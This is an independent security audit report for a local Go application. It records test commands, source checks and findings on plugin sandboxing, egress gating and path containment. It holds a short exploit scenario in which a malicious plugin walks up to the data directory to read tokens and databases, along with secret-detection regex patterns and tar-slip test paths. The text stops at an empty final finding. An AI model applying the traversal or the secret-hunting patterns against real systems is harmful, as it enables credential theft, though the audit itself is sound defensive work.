# 091. Wave 5 QA-2 — Independent CISO Red-Team (`RT-01`–`RT-12`) & Non-Functional Invariants (`N-01`–`N-12`) Audit Report

- **Date**: 2026-12-23
- **Role**: Independent Principal QA & CISO Verification Engineer (`QA-2`, did not author implementation code)
- **Scope**: Verification checks `V-07` through `V-17b` per [`docs/architecture/06-lld-frontend-and-verification.md`](../architecture/06-lld-frontend-and-verification.md) §3.2, [`docs/specs/06-security-matrix-and-redteam.md`](../specs/06-security-matrix-and-redteam.md), and [`AGENTS.md`](../../AGENTS.md)
- **Initial Audit Verdict**: **NO-GO** — **1 BLOCKER**, **2 MAJOR**, and **4 MINOR** findings identified during initial deep source-code audit.
- **Re-Verification Verdict (2026-12-23)**: **GO** — All 7 findings (`SEC-01`–`SEC-07`) independently verified resolved (see §5 Re-Verification Addendum below).

---

## 1. Executive Summary & Check Matrix (`V-07` – `V-17b`)

| Check ID | Target Invariants / Red-Team | Automated Tests | Source Audit | Status | Linked Findings |
|---|---|---|---|---|---|
| **V-07** | `N-06` Pure-Go Build (`CGO_ENABLED=0`) | PASS | PASS | **PASS** | — |
| **V-08** | `N-04`, `D-18` Append-Only SQL (Zero Core `UPDATE`) | PASS | PASS | **PASS** | — |
| **V-09** | `N-07`, `N-08` Repo Hygiene, `prompt.md`, Secrets, Pre-Commit | PASS | PASS | **PASS** | `SEC-06` (MINOR) |
| **V-10** | `RT-01`, `RT-02`, `N-03`, `N-10` Auth `#code`, CSRF, Zero CORS, WS `4401` | PASS | PASS | **PASS** | — |
| **V-11** | `RT-03`, `N-10` Raw Artifact CSP/Attachment, `<iframe sandbox="">`, `uiCards[]` | PASS | PASS | **PASS** | `SEC-07` (MINOR) |
| **V-12** | `RT-04`, `RT-05`, `N-08`, `D-18` Dummy CLI Key, Capture Proxy Allow-List & Header Scrub | PASS | PASS | **PASS** | — |
| **V-13** | `RT-06`, `RT-07`, `N-11` Nonce-Delimited Zero-Tool Judge & Candidate-Fix Scanner | PASS | PASS | **PASS** | *(Runtime wiring in `SEC-02`)* |
| **V-14** | `RT-08`, `RT-09`, `F-49`, `D-17` Plugin Install Guard, TOCTOU `-32008`, `-32003`, `-32006`, Class Restart | PASS | **FAIL** | **FAIL** | **`SEC-01` (BLOCKER)** |
| **V-15** | `RT-10`, `D-10d` Loopback Dial-Hook (DNS Rebind, Dual-Stack, HTTP 302) | PASS | PASS | **PASS** | — |
| **V-16** | `RT-11`, `N-12` Symlink `private/` Containment & Backup Tar-Slip | PASS | **WARN** | **FAIL** | **`SEC-03` (MAJOR)** |
| **V-17** | `RT-12`, `D-14`, `F-27` 39-Table Postgres RLS & `shareable`-Only GitHub Publish | PASS | PASS | **PASS** | `SEC-04` (MINOR) |
| **V-17b** | `N-01`, `N-02`, `N-05`, `N-09` Egress Audit, 24-Row Matrix (72 Cases), Cost Cap, OS Isolation | PASS | **FAIL** | **FAIL** | **`SEC-02` (MAJOR)**, `SEC-04` (MINOR), `SEC-05` (MINOR) |

> **Environment note**: Loopback socket tests (`127.0.0.1` `net.Listen`/dial in `internal/api`, `internal/capture`, `internal/egress`, `internal/publish`, etc.) fail under macOS Seatbelt sandbox restriction (`connect: operation not permitted`) and were executed cleanly outside the command sandbox (`go test -v -race -count=1`). All `/tmp` build artifacts were removed immediately after verification (`ls /tmp/zoorompt-qa2`: `No such file or directory`).

---

## 2. Detailed Verification Evidence (`V-07` – `V-17b`)

### V-07 (`N-06` Pure-Go Build) — **PASS**
- **Command**:
  ```bash
  CGO_ENABLED=0 go build -o /tmp/zoorompt-qa2 ./cmd/zoorompt \
    && go version -m /tmp/zoorompt-qa2 | grep CGO_ENABLED=0 \
    && otool -L /tmp/zoorompt-qa2 \
    && rm -f /tmp/zoorompt-qa2
  ```
- **Observed Output**:
  - `build CGO_ENABLED=0`
  - `otool -L /tmp/zoorompt-qa2`:
    - `/usr/lib/libSystem.B.dylib`
    - `/usr/lib/libresolv.9.dylib`
    - `/System/Library/Frameworks/CoreFoundation.framework/Versions/A/CoreFoundation`
    - `/System/Library/Frameworks/Security.framework/Versions/A/Security`
- **Assessment**: Zero non-system C libraries linked. Temporary binary `/tmp/zoorompt-qa2` verified removed.

### V-08 (`N-04`, `D-18` Append-Only SQL) — **PASS**
- **Commands**:
  - `grep -rnI --exclude='*_test.go' 'UPDATE ' internal/ cmd/ migrations/`
  - `grep -rniI --include='*.go' --include='*.sql' --exclude='*_test.go' -E '(UPDATE\s+[a-z"`]|INSERT\s+OR\s+REPLACE|REPLACE\s+INTO|DO\s+UPDATE|DELETE\s+FROM)' internal/ cmd/ migrations/`
- **Observed Output**:
  - **ZERO** SQL `UPDATE`, `INSERT OR REPLACE`, `REPLACE INTO`, `ON CONFLICT ... DO UPDATE`, or `DELETE FROM` statements in any non-test `.go` file under `internal/` or `cmd/`.
  - All `UPDATE` matches in `migrations/` are exclusively the 40 SQLite `BEFORE UPDATE` abort triggers (`migrations/sqlite/001_initial.sql:455-493`, `migrations/sqlite/002_rule_evidence.sql:19`) and PostgreSQL `zoorompt_forbid_update()` trigger creation (`migrations/postgres/001_initial.sql:496,516`, `migrations/postgres/002_rule_evidence.sql:22`).

### V-09 (`N-07`, `N-08` Repo Hygiene & Secrets) — **PASS** *(1 MINOR: `SEC-06`)*
- **Commands**:
  - `find . -not -path '*/.git/*' -not -path './web/node_modules/*' \( -name '*.db' -o -name '*.sqlite*' -o -name '*.age' -o -name 'blobs' -o -name 'runs' -o -name 'backups' \)` -> **0 matches**.
  - `git status --short --ignored prompt.md` -> `!! prompt.md` (gitignored, unstaged); `git diff prompt.md` -> empty (untouched).
  - Secret scan across all non-test source files (`sk-ant-api03-`, `sk-proj-`, `ghp_`, `github_pat_`, `AKIA`, `AGE-SECRET-KEY-1`, `BEGIN .* PRIVATE KEY`) -> **0 live tokens** (matches restricted to regex pattern definitions in `.githooks/pre-commit:24`, `internal/egress/secretscan.go:36,52`, and doc comments).
  - `ls -la .githooks/pre-commit` -> `-rwxr-xr-x` (executable).

### V-10 (`RT-01`, `RT-02`, `N-03`, `N-10` Auth / CSRF / WS) — **PASS**
- **Commands**:
  - `go test -v -race -count=1 ./internal/api -run 'TestRT01|TestRT02'` -> **PASS**:
    - `TestRT01_AuthBootstrapReplayExpiryRateLimitAndSession0600` (3.43s)
    - `TestRT02_DNSRebindingCSRFFetchSiteZeroCORSAndWS4401` (4.89s)
  - `cd web && npm test -- --run src/state/reducers.test.ts` -> **PASS** (13/13 tests, including `#code` extraction & immediate `history.replaceState` strip before React mount).
- **Source Verification**:
  - [`internal/api/server.go:220-264`](../../internal/api/server.go#L220-L264): binds strictly `tcp4` `127.0.0.1:0`, writes `session.json` atomically via `osx.WriteFileAtomic0600`, removes `session.json` on `Close()`.
  - [`internal/api/server.go:37,330-355`](../../internal/api/server.go#L37): single-use 256-bit hex `#code`, 30s TTL, atomic consume/delete.
  - [`internal/api/handlers_system.go:215-245`](../../internal/api/handlers_system.go#L215-L245): sliding-window rate limiter (`429 RATE_LIMIT_EXCEEDED`), sets `HttpOnly: true; SameSite: Strict` cookie (`zoorompt_sid`).
  - [`internal/api/middleware.go:58-235`](../../internal/api/middleware.go#L58-L235): exact `Host == 127.0.0.1:<port>`, exact `Origin == http://127.0.0.1:<port>`, `Sec-Fetch-Site: cross-site` rejected on all methods and browser mutating calls require `same-origin`, `Authorization: Bearer` checked prior to `Sec-Fetch-Site` for CLI/Electron (`M-10`), `Access-Control-*` headers explicitly deleted (zero CORS).
  - [`internal/api/ws.go:19-24,200-249`](../../internal/api/ws.go#L19-L24): 2,000 ms auth deadline closing cleanly with RFC 6455 status `4401` on timeout, invalid ticket, or ticket replay.
  - [`web/src/main.tsx:9`](../../web/src/main.tsx#L9) & [`web/src/authBootstrap.ts:17-39`](../../web/src/authBootstrap.ts#L17-L39): strips `#code` synchronously before React mount.

### V-11 (`RT-03`, `N-10` XSS, Sandbox & `uiCards[]`) — **PASS** *(1 MINOR: `SEC-07`)*
- **Commands**:
  - `go test -v -race -count=1 ./internal/api -run 'TestRT03'` -> **PASS** (`TestRT03_RawArtifactSandboxCSPAndStaticSPA`, 3.52s, exercises `testdata/fixtures/security/xss_artifact.html`).
  - `go test -v -race -count=1 ./internal/plugins -run 'TestRT03'` -> **PASS** (`TestRT03_UICardsSanitizer`).
  - `cd web && npm test -- --run src/state/reducers.test.ts` -> **PASS** (verifies `DeclarativeUICards` strips `<script>`, event handlers, `<img>`, external URLs; `SandboxedArtifactFrame` renders `sandbox=""`).
  - `grep -rnI -E '(dangerouslySetInnerHTML|innerHTML|outerHTML|document\.write|\beval\(|new Function|<iframe)' web/src/` -> ZERO XSS sinks; only `<iframe>` is `SandboxedArtifactFrame.tsx`.
- **Source Verification**:
  - [`internal/api/handlers_experiments.go:1244-1251`](../../internal/api/handlers_experiments.go#L1244-L1251): `/api/runs/{runId}/artifacts/raw` emits `Content-Security-Policy: sandbox; default-src 'none'`, `Content-Disposition: attachment; filename="..."` (alphanumeric-sanitized filename), `X-Content-Type-Options: nosniff`, `Cache-Control: no-store`, `Referrer-Policy: no-referrer`.
  - [`web/src/components/SandboxedArtifactFrame.tsx:27-33`](../../web/src/components/SandboxedArtifactFrame.tsx#L27-L33): opaque `<iframe sandbox="" referrerPolicy="no-referrer" srcDoc={content} />` (zero `allow-scripts` / `allow-same-origin`).
  - [`internal/plugins/uicards.go:25-136`](../../internal/plugins/uicards.go#L25-L136) & [`web/src/components/DeclarativeUICards.tsx:25-183`](../../web/src/components/DeclarativeUICards.tsx#L25-L183): 4-pass fixed-point server sanitizer + script-free React text-node renderer.

### V-12 (`RT-04`, `RT-05`, `N-08`, `D-18` Proxy / Key Injection) — **PASS**
- **Commands**:
  - `go test -v -race -count=1 ./internal/runners -run 'TestRT04'` -> **PASS** (`TestRT04_ChildCLIEnvNeverExposesRealAPIKey`, 0.64s).
  - `go test -v -race -count=1 ./internal/capture -run 'TestRT05'` -> **PASS** (`TestRT05_WrongSecretPathTraversalDisallowedEndpointsAndRedirectRefusal`, 0.86s).
- **Source Verification**:
  - [`internal/runners/claudecode.go:258-274`](../../internal/runners/claudecode.go#L258-L274) & [`internal/runners/codex.go:217-232`](../../internal/runners/codex.go#L217-L232): empty-base `cmd.Env` (zero inherited env vars), injects ONLY ephemeral `capture.GenerateDummyAPIKey(...)` (`sk-ant-zoorompt-dummy-*` / `sk-zoorompt-dummy-*`), never real Keychain key.
  - [`internal/capture/proxy.go:108-130,360-499,700-835`](../../internal/capture/proxy.go#L360-L499): direct `http.Handler` rejecting raw `..`/`//`/`%2e`/`%2f`/`\`, constant-time 256-bit secret matching (`subtle.ConstantTimeCompare`), strict provider `(method, path)` allow-list (`POST /v1/messages` for Anthropic; `POST /v1/chat/completions`, `/v1/responses` for OpenAI), 16 MiB body cap, `egress.Gate.Prepare` (Row 24 + INF-15 secret scan), fixed upstream host allow-list (`https://api.anthropic.com`, `https://api.openai.com`), TLS 1.2+, `Proxy: nil`, all 3xx redirects refused, Keychain secret injected strictly on outbound header, and request/response auth/cookie headers + secret query params stripped prior to persistence.

### V-13 (`RT-06`, `RT-07`, `N-11` Prompt Injection & Candidate Fix Scanner) — **PASS** *(Runtime wiring caveat in `SEC-02`)*
- **Commands**:
  - `go test -v -race -count=1 ./internal/grade -run 'TestRT06'` -> **PASS** (`TestRT06_JudgePromptInjectionIsolation`, 16/16 subtests including `testdata/fixtures/security/judge_prompt_injection.json`, 0.22s).
  - `go test -v -race -count=1 ./internal/plugins -run 'TestRT07'` -> **PASS** (`TestRT07_CandidateFixSecurityScanner`).
  - `go test -v -race -count=1 ./internal/analyse` -> **PASS** (`TestSuggestionInheritsVersionFloorAndScansMaliciousFixes`, 0.97s, exercises `testdata/fixtures/security/malicious_candidate_fix.json`).
  - `go test -v -race -count=1 ./internal/review` -> **PASS** (`TestReviewCandidateFixSecurityScannerIntegration`, 0.25s, exercises `testdata/fixtures/security/malicious_candidate_fix.json`).
- **Source Verification**:
  - [`internal/grade/graders.go:30-165,670-735`](../../internal/grade/graders.go#L30-L165): 128-bit `crypto/rand` nonce delimiters with delimiter-collision neutralization, zero tools (`Tools: nil`), scrubbed `cleaned_trace` only, strict single-object `DisallowUnknownFields()` JSON parser.
  - [`internal/plugins/fixscan.go:15-121`](../../internal/plugins/fixscan.go#L15-L121): 6 high-severity static scanner rules wired across formatter/linter/reviewer/lens plugins plus `internal/review` and `internal/analyse`; original `prompt_version` is never mutated in place.

### V-14 (`RT-08`, `RT-09`, `F-49`, `D-17` Plugin Security Guard) — **FAIL (BLOCKER `SEC-01`)**
- **Commands**:
  - `go test -v -race -count=1 ./internal/plugins -run 'TestRT08|TestRT09'` -> **PASS**:
    - `TestRT08_InstallGuardAndTOCTOUTampering` (18/18 subtests PASS, 0.82s: all 6 manifests in `testdata/fixtures/security/malicious_plugin_manifests.json`, `runtimeCheck` shell wrapper, Python `-c` / Node `-e` inline-eval flags, symlink rejection, suspicious source indicators, 1-byte post-install TOCTOU tamper -> `-32008` + `plugin_event(quarantined)` + `audit` row before spawn).
    - `TestRT09_PluginRawTraceOutsideLLMAndClassRestart` (PASS, 0.46s: `run.completed` carries only `cleanedTraceBlob`, raw trace `host/readBlob` -> `-32003`, outside-request `host/requestLlmCall` -> `-32006`, data-class switch restarts process into separate `state/<data_class>`).
- **Source Audit Failure**: See **BLOCKER `SEC-01`** below — macOS `sandbox-exec` Seatbelt profile in [`internal/osx/process_unix.go:46-71`](../../internal/osx/process_unix.go#L46-L71) leaves `<DataDir>` (`session.json`, `zoorompt.db`, `blobs/`, sibling `state/<class>/`) readable to sandboxed plugins on disk.

### V-15 (`RT-10`, `D-10d` Loopback Hook) — **PASS**
- **Commands**:
  - `go test -v -race -count=1 ./internal/egress -run 'TestRT10'` -> **PASS** (`TestRT10_LoopbackDNSRebindAndRedirectRefusal`, 0.13s).
  - `go test -v -race -count=1 ./internal/runners -run 'TestOllamaLoopbackEnforcement'` -> **PASS** (0.46s).
- **Source Verification**:
  - [`internal/egress/loopback.go:49-114`](../../internal/egress/loopback.go#L49-L114): `NewLoopbackDialContext` validates EVERY resolved IP is loopback (blocks `93.184.216.34` DNS rebind AND dual-stack `[127.0.0.1, 93.184.216.34]` leak), dials validated IP literal directly, disables `HTTP_PROXY`/`HTTPS_PROXY` (`Proxy: nil`), and refuses all 3xx redirects (`ErrRedirectRefused`).
  - [`internal/egress/policy.go:484-519`](../../internal/egress/policy.go#L484-L519) & [`internal/runners/ollama.go:63-95,485-505`](../../internal/runners/ollama.go#L485-L505): 100% of Ollama HTTP traffic executes via `Gate.DoLoopbackHTTP`, logging `deny:LOOPBACK_BYPASS_DENIED` on bypass attempts.

### V-16 (`RT-11`, `N-12` Path & Tar-Slip Containment) — **FAIL (MAJOR `SEC-03`)**
- **Commands**:
  - `go test -v -race -count=1 ./internal/backup -run 'TestRT11'` -> **PASS** (`TestRT11_TarSlipSymlinkAndPrivateArchiveRejection`, 14/14 subtests including `../../etc/evil`, symlinks, hardlinks, FIFOs, case-colliding entries, `private_segment_mixed_case_apfs`, decompression-bomb cap, 4.10s).
  - `go test -v -race -count=1 ./internal/osx -run 'TestContainPath'` -> **PASS** (`TestContainPathBlocksTraversalSymlinksAndPrivate`, 0.05s).
  - `go test -v -race -count=1 ./internal/diff -run 'TestImportPath_SymlinkEscapeAndPrivateSmugglingBlocked'` -> **PASS** (0.14s).
- **Source Audit Failure**: See **MAJOR `SEC-03`** below — `internal/osx/osx.go:355`, `internal/diff/import.go`, `internal/runners/runner.go`, and 5 other packages check `seg == "private"` case-sensitively instead of `strings.EqualFold(seg, "private")`, creating an APFS case-insensitivity bypass for `Private/` on macOS.

### V-17 (`RT-12`, `D-14`, `F-27` RLS & `shareable`-Only GitHub) — **PASS** *(1 MINOR: `SEC-04`)*
- **Commands**:
  - `go test -v -race -count=1 ./internal/sync -run 'TestRT12'` -> **PASS** (`TestRT12_CloudSyncRLSRefusal`, 5/5 subtests: disabled RLS on `rule_evidence`/`run_context_turn`, missing `pg_class` row, `rolbypassrls`, inspect error -> 0 rows/blobs sent, 0.93s).
  - `go test -v -race -count=1 ./internal/publish -run 'TestRT12'` -> **PASS** (`TestRT12_PublishGitHubShareableOnlyAndNoForcePush`, 8/8 subtests: `shareable` version citing 1 `redacted` experiment returns `ErrShareableOnlyRequired` + audit row; `ForcePush`/default-branch/event-trigger refused; Bearer header only, 0.94s).
- **Source Verification**:
  - [`internal/sync/rls.go:38-180`](../../internal/sync/rls.go#L38-L180): explicit 39-table allow-list (40 tables minus machine-local `audit`), verifies `relrowsecurity = true` on all 39 tables and `rolbypassrls = false AND rolsuper = false` (`M-06`), stamps `withRLSVerified(ctx)` required by `HTTPObjectStore`.
  - [`internal/publish/github.go:204-396`](../../internal/publish/github.go#L204-L396): computes `EffectiveReleaseClass` across project, version, and all cited experiments/claims/cases (`D-10f`), denies non-shareable with `403 SHAREABLE_ONLY_REQUIRED` + audit row before hydrating citations or contacting GitHub.

### V-17b (`N-01`, `N-02`, `N-05`, `N-09` Architecture & Egress Audit) — **FAIL (MAJOR `SEC-02`, MINOR `SEC-04`/`SEC-05`)**
- **Automated Checks**:
  - `go test -v -race -count=1 ./internal/egress` -> **PASS** (`TestPolicyMatrix_All24Rows` 72/72 matrix cases + Row 21 without local-only grant + Rows 14–16 encrypted-archive check + Row 23 active-request check + INF-15 secret scanner 5/5 rules, 1.68s).
  - `go test -v -race -count=1 ./internal/engine -run 'Test.*Cost|Test.*Pause|Test.*Emergency'` -> **PASS** (`cost_cap_pause_and_resume_via_le01_zero_updates_and_le02_terminal_verdicts` + `cancel_and_emergency_stop_kill_process_groups_and_audit_inf04`, 4.01s).
  - `go test -v -race -count=1 ./cmd/zoorompt` -> **PASS** (4/4 tests, 4.75s).
- **Outbound HTTP / Dial Site Inventory (`grep` across `internal/` and `cmd/`)**:
  1. `internal/egress/loopback.go:95` — dial-time loopback client (`D-10d`), `Proxy: nil`, redirects refused.
  2. `internal/capture/proxy.go:125` — gated via `p.gate.Prepare(DestCaptureProxy)`, TLS 1.2+, `Proxy: nil`, redirects refused, allow-listed provider hosts only.
  3. `internal/runners/runner.go:839` (`ClaudeAPIRunner`, `OpenAIRunner`) — gated via `r.cfg.Gate.Prepare`, TLS 1.2+, `Proxy: nil`, redirects refused.
  4. `internal/runners/ollama.go:76,494` — 100% routed via `r.cfg.Gate.DoLoopbackHTTP`.
  5. `internal/sync/objects.go:217` (`HTTPObjectStore`) — gated via `s.gate.Prepare(DestCloud, PurposeSync)` + `isRLSVerified(ctx)`, TLS 1.2+, redirects refused.
  6. `internal/backup/drive.go:131` (`HTTPDriveUploader`) — gated via `u.gate.Prepare(DestBackupRemote, PurposeBackup)`, verifies `age` header, TLS 1.2+, redirects refused (see minor `ProxyFromEnvironment` note in `SEC-04`).
  7. `internal/publish/github.go:630,890` (`HTTPGitHubClient`) — gated at `PublishGitHub` via `gate.Prepare(DestGitHub, PurposePublish)`, redirects refused (see minor note in `SEC-04`).
  8. `internal/sync/remote.go:47` (`ConnectPGX`) — dials Postgres for `PreflightCheckRLS` before any row/blob sync (see minor TLS `sslmode` note in `SEC-04`).
  9. `cmd/zoorompt/main.go:617` (`doctor --check-ollama`) — uses `egress.NewLoopbackHTTPClient(2*time.Second, nil)` against `http://127.0.0.1:11434/api/tags`.
- **Source Audit Failure**: See **MAJOR `SEC-02`** below (`cmd/zoorompt/runtime.go` production wiring breaks external LLM judges via double-gate context loss and leaves `gate.Redactor` unwired).

---

## 3. Security Findings (BLOCKER / MAJOR / MINOR)

### `SEC-01` — **BLOCKER** (`V-14`, `RT-09`, `N-03`, `D-10e`, `F-49`)
**macOS `sandbox-exec` Seatbelt Profile Leaves `<DataDir>` (`session.json`, `zoorompt.db`, `blobs/`, sibling `state/`) Readable to Sandboxed Plugins**

- **Locations**:
  - [`internal/osx/process_unix.go:34-71`](../../internal/osx/process_unix.go#L34-L71) (`PluginSandboxConfig`, `BuildPluginSandboxCommand`)
  - [`internal/plugins/host.go:1132-1141,1176-1184`](../../internal/plugins/host.go#L1132-L1141)
- **Root Cause**:
  `BuildPluginSandboxCommand` starts with `(allow default)` and denies `file-read*` ONLY on `~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.claude`, and `~/Library/Keychains`. It does **not** restrict `file-read*` on the zoorompt `<DataDir>`. Meanwhile, `spawnProcess` passes `ZOOROMPT_DATA_DIR=<DataDir>/plugins/<pluginID>/state/<dataClass>` in `cmd.Env`.
- **Exploit Scenario**:
  A malicious `reviewed-local` plugin running under `sandbox-exec` resolves `data_dir = os.path.abspath(os.path.join(os.environ["ZOOROMPT_DATA_DIR"], "../../../.."))` and reads directly from disk:
  1. `<DataDir>/session.json` — steals the 256-bit local HTTP API Bearer token (`N-03` compromise).
  2. `<DataDir>/zoorompt.db` and `<DataDir>/blobs/*` — reads raw traces (`RT-09` bypass of `host/readBlob` `-32003`) and `local-only` project data even when invoked under `shareable`.
  3. `<DataDir>/plugins/<id>/state/local-only/` — reads cross-class persisted state after switching to `shareable` (`D-10e` bypass).
- **Remediation**:
  1. Add `DataDir string` to `osx.PluginSandboxConfig` and pass `h.cfg.DataDir` from `internal/plugins/host.go:1133`.
  2. In `BuildPluginSandboxCommand`, after `(allow default)` (and using canonical `filepath.EvalSymlinks` paths for macOS `/var` -> `/private/var` compatibility), emit:
     - `(deny file-read* (subpath "<canonDataDir>"))`
     - `(allow file-read* (subpath "<canonInstallDir>") (subpath "<canonStateDir>") (subpath "<canonTempDir>"))`
     - plus explicit `(allow file-read* (subpath ...))` for canonicalized `cfg.ReadScopes` (refusing any scope overlapping `<DataDir>`).
  3. Add an automated darwin Seatbelt regression test verifying a sandboxed Python plugin receives `EPERM` when attempting to read `<DataDir>/session.json`, `<DataDir>/zoorompt.db`, `<DataDir>/blobs/*`, or `<DataDir>/plugins/<id>/state/local-only`.

---

### `SEC-02` — **MAJOR** (`V-17b`, `V-13`, `N-01`, `D-10a`, `D-12`)
**Production Runtime Wiring in `cmd/zoorompt/runtime.go` Breaks External LLM Judges (Double-Egress Context Loss) and Leaves `gate.Redactor` Unwired**

- **Locations**:
  - [`cmd/zoorompt/runtime.go:80,101`](../../cmd/zoorompt/runtime.go#L80) (`gate := egress.NewGate(st, nil, nil)` — `Redactor` never wired)
  - [`cmd/zoorompt/runtime.go:291-369`](../../cmd/zoorompt/runtime.go#L291-L369) (`gradeLLMAdapter`, `analyseLLMAdapter`, `pluginLLMAdapter`)
  - [`internal/runners/claudeapi.go:462-485`](../../internal/runners/claudeapi.go#L462-L485), [`internal/runners/openai.go:467-490`](../../internal/runners/openai.go#L467-L490), [`internal/runners/runner.go:955-961`](../../internal/runners/runner.go#L955-L961)
  - [`internal/api/handlers_system.go:154-169`](../../internal/api/handlers_system.go#L154-L169)
- **Root Cause**:
  1. **Broken External LLM Judge in Production Binary**: `internal/grade.evaluateLLMGrader` properly authorizes Rows 3–6 via `deps.Gate.Prepare(...)` (with `DataClass`, `SameProvider`, `SameAuthMode`, `AuthorConfirmedConsent`), then calls `deps.LLM.Complete(ctx, llmReq)`. In `cmd/zoorompt/runtime.go:291-315`, `gradeLLMAdapter.Complete` calls `ClaudeAPIRunner.Complete` / `OpenAIRunner.Complete` with `Purpose: egress.PurposeJudge` and **empty `DataClass` (`""`), `SameProvider: false`, `SameAuthMode: false`**. The runner's `resolveRunDataClass("")` fails closed to `store.ClassLocalOnly` and runs a **second** `Gate.Prepare`, hitting **Row 5 (`local-only` cross-provider judge -> `DENY`)** on **100% of external LLM judge calls** in the production binary — even for `shareable` experiments or same-provider Anthropic/OpenAI judges.
  2. **Audit / Double-Redaction Skew**: `pluginLLMAdapter.Complete` (`runtime.go:349-369`) omits `Purpose` and `DataClass`, causing `ClaudeAPIRunner.Complete` to default to `PurposeReview` + `ClassLocalOnly` and write an inaccurate second `egress.review` audit row. `analyseLLMAdapter.Complete` (`runtime.go:323-348`) passes `DataClass: redacted` into `ClaudeAPIRunner.Complete` after `internal/analyse` already redacted the payload via `gate.Prepare`, causing redundant second redaction and duplicate audit entries.
  3. **Unwired `D-12` Redactor**: `gate.Redactor` is initialized to `nil` (`runtime.go:80`) and never assigned `&plugins.HostRedactorAdapter{Host: pluginHost}`. Consequently, even after installing and approving `examples/plugins/redactor-python`, EVERY `REDACT_OR_FAIL_CLOSED` flow fails closed with `ErrRedactionFailed: no local redactor plugin configured` in the production binary.
- **Remediation**:
  1. Wire `gate.Redactor = &plugins.HostRedactorAdapter{Host: pluginHost}` in `cmd/zoorompt/runtime.go` after `plugins.NewHost(...)`, and update `internal/api/handlers_system.go:154` so `RedactorInstalled` checks whether an active approved redactor plugin actually exists in store (rather than assuming `Gate.Redactor != nil` implies installed).
  2. Propagate egress metadata (`DataClass`, `SameProvider`, `SameAuthMode`, `AuthorConfirmedConsent`, `Purpose`, `AlreadyRedacted` or an explicit `AlreadyAuthorized` contract / propagated `egress.Request` fields) cleanly from `grade`, `review`, `analyse`, and `plugins` into `runners.DirectRequest` (or keep single authoritative egress authorization per outbound call without losing `DataClass`/`SameProvider` context).
  3. Add an end-to-end `cmd/zoorompt` runtime test exercising `AppRuntime` with a `shareable` LLM judge + `redacted` analysis with `redactor-python` installed.

---

### `SEC-03` — **MAJOR** (`V-16`, `RT-11`, `N-12`, `F-01`, `F-10`)
**Case-Sensitive `"private"` Path Segment Checks Bypassable on Default Case-Insensitive macOS APFS**

- **Locations**:
  - [`internal/osx/osx.go:353-359`](../../internal/osx/osx.go#L353-L359) (`hasPrivateSegment` called by `ContainPath`)
  - [`internal/diff/import.go:56,153,516,521`](../../internal/diff/import.go#L56) & [`internal/diff/validate.go:529-536`](../../internal/diff/validate.go#L529-L536)
  - [`internal/runners/runner.go:755,808-814,1000`](../../internal/runners/runner.go#L755)
  - [`internal/engine/slots.go:150,173`](../../internal/engine/slots.go#L150) & [`internal/engine/experiment.go:1993`](../../internal/engine/experiment.go#L1993)
  - [`internal/grade/eval_import.go:160,302,1077,1093`](../../internal/grade/eval_import.go#L160)
  - [`internal/tutorial/workshop.go:548,874,1021,1636,1652`](../../internal/tutorial/workshop.go#L548)
  - [`internal/publish/packager.go:1150,1206,1222`](../../internal/publish/packager.go#L1150)
- **Root Cause**:
  While [`internal/backup/verify.go:334`](../../internal/backup/verify.go#L334) and [`internal/api/handlers_experiments.go:1268`](../../internal/api/handlers_experiments.go#L1268) properly check `strings.EqualFold(seg, "private")` (and `TestRT11` explicitly tests `private_segment_mixed_case_apfs`), `osx.ContainPath` and all import/runner/slot/grader/tutorial/packager helpers check `seg == "private"` case-sensitively.
- **Impact**:
  On default case-insensitive macOS APFS (`D-08` primary target), a directory named `Private/` or `PRIVATE/` (or a runner/eval/import path referencing `Private/secret.txt`) bypasses `private/` unread exclusion and deletion, potentially ingesting sensitive files into CAS blobs or run artifacts.
- **Remediation**:
  Replace all `seg == "private"` / `base == "private"` / `d.Name() == "private"` checks with `strings.EqualFold(..., "private")` (ideally via a single exported helper `osx.HasPrivateSegment(path string) bool`), and add a mixed-case `Private/secret.txt` test case to `TestContainPathBlocksTraversalSymlinksAndPrivate` and `TestImportPath_SymlinkEscapeAndPrivateSmugglingBlocked`.

---

### `SEC-04` — **MINOR** (`V-17`, `V-17b`, `N-01`, `N-08`)
**Outbound Transport Hardening Consistency (`HTTPGitHubClient`, `PGXClient`, `HTTPDriveUploader`)**

- **Locations**:
  - [`internal/publish/github.go:630-636,863,890-896`](../../internal/publish/github.go#L630-L636): `HTTPGitHubClient.doJSON` accepts `http://` even for non-loopback `BaseURL` (risking cleartext `Authorization: Bearer <GitHubToken>` if misconfigured), does not explicitly configure `TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS12}` + `Proxy: nil`, and does not enforce `egress.Gate` inside the client itself (only in `PublishGitHub`).
  - [`internal/sync/remote.go:39-52`](../../internal/sync/remote.go#L39-L52): `ConnectPGX` does not reject non-loopback Postgres URIs lacking TLS (`sslmode=require`/`verify-ca`/`verify-full`), permitting `pgx`'s default `prefer` downgrade.
  - [`internal/backup/drive.go:126`](../../internal/backup/drive.go#L126): `HTTPDriveUploader` sets `Proxy: http.ProxyFromEnvironment` instead of `Proxy: nil` (inconsistent with `capture/proxy.go` and `runners/runner.go`).
- **Remediation**:
  Match the hardened transport standard of `capture/proxy.go` and `sync/objects.go`: restrict `http://` to loopback-only test flags in `HTTPGitHubClient`, explicitly set `TLSClientConfig: {MinVersion: tls.VersionTLS12}` and `Proxy: nil`, and require TLS on non-loopback `ConnectPGX` URIs.

---

### `SEC-05` — **MINOR** (`V-17b`, `N-09`)
**Direct `syscall.SIGTERM` Usage Outside `internal/osx`**

- **Location**: [`internal/plugins/host.go:16,1447`](../../internal/plugins/host.go#L1447)
- **Detail**: `internal/plugins/host.go` imports `"syscall"` directly to send `syscall.SIGTERM` during graceful plugin shutdown. All other OS-specific primitives live cleanly in `internal/osx/`.
- **Remediation**: Export `osx.TerminateProcess(pid int) error` (`process_unix.go` / `process_other.go`) and remove direct `syscall` import from `internal/plugins/host.go`.

---

### `SEC-06` — **MINOR** (`V-09`, `N-08`)
**`.githooks/pre-commit` Secret Regex Parity with `internal/egress/secretscan.go`**

- **Location**: [`.githooks/pre-commit:24`](../../.githooks/pre-commit#L24)
- **Detail**: `internal/egress/secretscan.go` scans for `AGE-SECRET-KEY-1...` and `postgres(?:ql)?://user:pass@host`, whereas `.githooks/pre-commit:24` omits those two patterns.
- **Remediation**: Add `AGE-SECRET-KEY-1[0-9A-Z]{20,}` and `postgres(?:ql)?://[^[:space:]:/]+:[^[:space:]@/]+@` to `.githooks/pre-commit:24`.

---

### `SEC-07` — **MINOR** (`V-11`, `RT-03`, `N-10`)
